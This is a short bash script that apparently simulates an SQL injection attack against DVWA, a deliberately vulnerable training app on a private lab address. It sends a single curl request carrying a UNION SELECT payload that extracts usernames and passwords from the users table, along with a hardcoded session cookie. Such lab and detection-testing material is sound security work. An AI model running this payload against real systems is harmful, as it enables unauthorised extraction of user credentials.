#!/bin/bash

# SQL Injection attack simulation targeting DVWA
DVWA_URL="http://192.168.18.104/DVWA/vulnerabilities/sqli/"
COOKIE="security=low; PHPSESSID=h5co2iijt36nhksl22j9het2ko"

# Send the SQL injection payload
curl -s -b "$COOKIE" "${DVWA_URL}?id=1%27+UNION+SELECT+user%2C+password+FROM+users--+-&Submit=Submit" > /dev/null

echo "[+] SQL Injection attempt sent at $(date)"
